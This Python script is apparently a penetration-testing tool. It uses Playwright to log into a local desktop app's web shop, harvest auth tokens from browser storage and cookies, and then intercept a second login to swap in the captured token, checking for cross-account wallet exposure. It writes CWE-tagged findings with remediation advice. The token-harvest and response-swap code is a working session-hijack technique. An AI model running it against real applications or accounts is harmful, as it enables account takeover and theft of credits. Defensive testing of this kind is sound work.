from __future__ import annotations

import argparse
import json
import re
import sys
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from analyzer.modules.network_protocol.local_http_posture import discover_process_tcp_ports

TOKEN_KEY_RE = re.compile(r"(token|auth|session|jwt)", re.IGNORECASE)
CREDIT_MARKER_RE = re.compile(r"(\+\d+\s*cr|\b\d+\s*credits\b)", re.IGNORECASE)


def _load_playwright():
    try:
        from playwright.sync_api import sync_playwright
        return sync_playwright
    except ImportError:
        print(
            "[!] Playwright is not installed. Run:\n"
            "    pip install playwright\n"
            "    playwright install chromium",
            file=sys.stderr,
        )
        sys.exit(2)


def _login_ui(page, username: str, password: str) -> None:
    sign_in_btn = page.locator("button:has-text('SIGN IN'), a:has-text('SIGN IN')").first
    if sign_in_btn.is_visible():
        sign_in_btn.click()
        page.wait_for_timeout(400)

    user_input = page.locator("input[name='username'], input[placeholder*='user' i], input[type='text']").first
    pass_input = page.locator("input[name='password'], input[type='password']").first
    user_input.fill(username)
    pass_input.fill(password)

    submit_btn = page.locator("button:has-text('SIGN IN'), button[type='submit']").last
    submit_btn.click()
    page.wait_for_timeout(1000)


def _logout_ui(page) -> bool:
    logout_btn = page.locator("button:has-text('Log out'), a:has-text('Log out'), button:has-text('Logout')").first
    if logout_btn.is_visible():
        logout_btn.click()
        page.wait_for_timeout(800)
        return True
    return False


def _open_wallet(page) -> str:
    wallet_link = page.locator("a:has-text('Wallet'), button:has-text('Wallet')").first
    if wallet_link.is_visible():
        wallet_link.click()
        page.wait_for_timeout(800)
    return page.inner_text("body")


def run_browser_session_audit(
    base_url: str,
    user_a: str,
    pass_a: str,
    user_b: str,
    pass_b: str,
    out_dir: Path,
    headless: bool = True,
) -> Dict[str, Any]:
    sync_playwright = _load_playwright()
    out_dir.mkdir(parents=True, exist_ok=True)
    findings: List[Dict[str, Any]] = []
    url = base_url.rstrip("/")

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=headless)
        context = browser.new_context(viewport={"width": 1366, "height": 860})
        page = context.new_page()

        # 1. Open app & log in as User B (victim/high-balance account)
        try:
            page.goto(url, wait_until="networkidle", timeout=15000)
        except Exception as exc:
            print(f"[!] Could not reach {url}: {exc}", file=sys.stderr)
            print("    Ensure the desktop app is open and its local web/shop listener is active.", file=sys.stderr)
            browser.close()
            sys.exit(1)

        _login_ui(page, user_b, pass_b)
        ls_b: Dict[str, str] = page.evaluate("() => Object.assign({}, window.localStorage)")
        ss_b: Dict[str, str] = page.evaluate("() => Object.assign({}, window.sessionStorage)")
        cookies_b = context.cookies()
        token_keys_b = {k: v for k, v in ls_b.items() if TOKEN_KEY_RE.search(k)}
        captured_user_b_token: Optional[str] = next(iter(token_keys_b.values()), None)

        shot_tb14 = out_dir / "tb2_14_local_storage_verified.png"
        page.screenshot(path=str(shot_tb14), full_page=True)

        if token_keys_b or any(TOKEN_KEY_RE.search(k) for k in ss_b):
            findings.append(
                {
                    "check_id": "TCP-WEB-STOR-002",
                    "ref": "TB2-14",
                    "title": "Authentication Token Stored in Browser Local Storage (Live Verified)",
                    "status": "Fail",
                    "severity": "Medium",
                    "cwe": "CWE-922",
                    "cvss": 5.4,
                    "affected_asset": url,
                    "summary": f"Live browser inspection confirmed token key(s) {sorted(token_keys_b.keys())} persisted in window.localStorage.",
                    "evidence": {
                        "local_storage_keys": sorted(token_keys_b.keys()),
                        "session_storage_keys": sorted(ss_b.keys()),
                        "token_lengths": {k: len(v) for k, v in token_keys_b.items()},
                        "non_httponly_cookies": [c["name"] for c in cookies_b if not c.get("httpOnly")],
                        "screenshot": str(shot_tb14),
                    },
                    "remediation": "Replace localStorage token storage with Secure, HttpOnly, SameSite cookies and enforce CSP.",
                }
            )

        wallet_b_text = _open_wallet(page)
        b_credit_markers = sorted(set(CREDIT_MARKER_RE.findall(wallet_b_text)))
        logged_out_b = _logout_ui(page)
        ls_after_logout: Dict[str, str] = page.evaluate("() => Object.assign({}, window.localStorage)")
        lingering_keys = [k for k in token_keys_b if k in ls_after_logout and ls_after_logout[k] == token_keys_b[k]]

        # 2. Automated TB2-15 Burp-style Login Response Token Swap via Playwright page.route()
        swapped_ok = False
        if captured_user_b_token:
            def _swap_login_token(route):
                nonlocal swapped_ok
                resp = route.fetch()
                try:
                    data = resp.json()
                    if isinstance(data, dict) and "token" in data:
                        data["token"] = captured_user_b_token
                        swapped_ok = True
                        route.fulfill(
                            status=resp.status,
                            headers=resp.headers,
                            body=json.dumps(data),
                        )
                        return
                except Exception:
                    pass
                route.fulfill(response=resp)

            page.route("**/api/login", _swap_login_token)

        _login_ui(page, user_a, pass_a)
        wallet_a_after_swap = _open_wallet(page)
        shot_tb15 = out_dir / "tb2_15_token_swap_wallet.png"
        page.screenshot(path=str(shot_tb15), full_page=True)

        a_credit_markers = sorted(set(CREDIT_MARKER_RE.findall(wallet_a_after_swap)))
        leaked_markers = [m for m in b_credit_markers if m in a_credit_markers and not m.startswith("0 ")]
        stale_user_b_ref = (user_b.lower() in wallet_a_after_swap.lower()) and (user_a.lower() != user_b.lower())

        if lingering_keys or leaked_markers or stale_user_b_ref:
            findings.append(
                {
                    "check_id": "TCP-WEB-STATE-003",
                    "ref": "TB2-15",
                    "title": "Logged-Out Token Accepted / Cross-Account Client State Exposure (Live Verified)",
                    "status": "Fail",
                    "severity": "High" if (swapped_ok and (leaked_markers or stale_user_b_ref)) else "Medium",
                    "cwe": "CWE-613",
                    "cvss": 7.1 if (swapped_ok and (leaked_markers or stale_user_b_ref)) else 5.9,
                    "affected_asset": f"{url}/api/login",
                    "summary": "Automated login-response token swap and logout check confirmed stale/logged-out session state leakage.",
                    "evidence": {
                        "logout_button_clicked": logged_out_b,
                        "token_swap_executed": swapped_ok,
                        "lingering_token_keys_after_logout": lingering_keys,
                        "leaked_wallet_markers_from_user_b": leaked_markers,
                        "user_b_identity_visible_in_user_a_dom": stale_user_b_ref,
                        "screenshot": str(shot_tb15),
                    },
                    "remediation": "Invalidate tokens server-side on logout, clear localStorage and in-memory UI state synchronously, and gate protected views behind server session revalidation.",
                }
            )

        browser.close()

    report = {
        "tool": "TIRtcp Browser Session Audit",
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
        "target_url": url,
        "findings_count": len(findings),
        "findings": findings,
    }
    report_path = out_dir / "browser_session_findings.json"
    report_path.write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(f"[+] Browser session audit complete -> {report_path} (Findings: {len(findings)})")
    return report


def main() -> None:
    parser = argparse.ArgumentParser(description="Live Playwright audit for TB2-14 (localStorage) & TB2-15 (token-swap/logout state).")
    parser.add_argument("--url", default="auto", help="Running local web URL or 'auto' to discover from --process-name")
    parser.add_argument("--process-name", default="ModernPaint", help="Windows process name when --url auto is used")
    parser.add_argument("--user-a", required=True, help="First test account username (e.g., attacker / 0 balance)")
    parser.add_argument("--pass-a", required=True, help="First test account password")
    parser.add_argument("--user-b", required=True, help="Second test account username (e.g., hacker / with balance)")
    parser.add_argument("--pass-b", required=True, help="Second test account password")
    parser.add_argument("--out", default="reports/browser_session_audit", help="Output directory for JSON and screenshots")
    parser.add_argument("--headed", action="store_true", help="Show browser window while running")
    args = parser.parse_args()

    target_url = args.url
    if target_url.lower() == "auto":
        ports = discover_process_tcp_ports(args.process_name)
        if not ports:
            print(f"[!] No listening TCP port found for process '{args.process_name}'. Open the app and its Shop view first.", file=sys.stderr)
            sys.exit(1)
        target_url = f"http://127.0.0.1:{ports[0]}"
        print(f"[*] Auto-discovered {args.process_name} local listener: {target_url}")

    run_browser_session_audit(
        base_url=target_url,
        user_a=args.user_a,
        pass_a=args.pass_a,
        user_b=args.user_b,
        pass_b=args.pass_b,
        out_dir=Path(args.out),
        headless=not args.headed,
    )


if __name__ == "__main__":
    main()
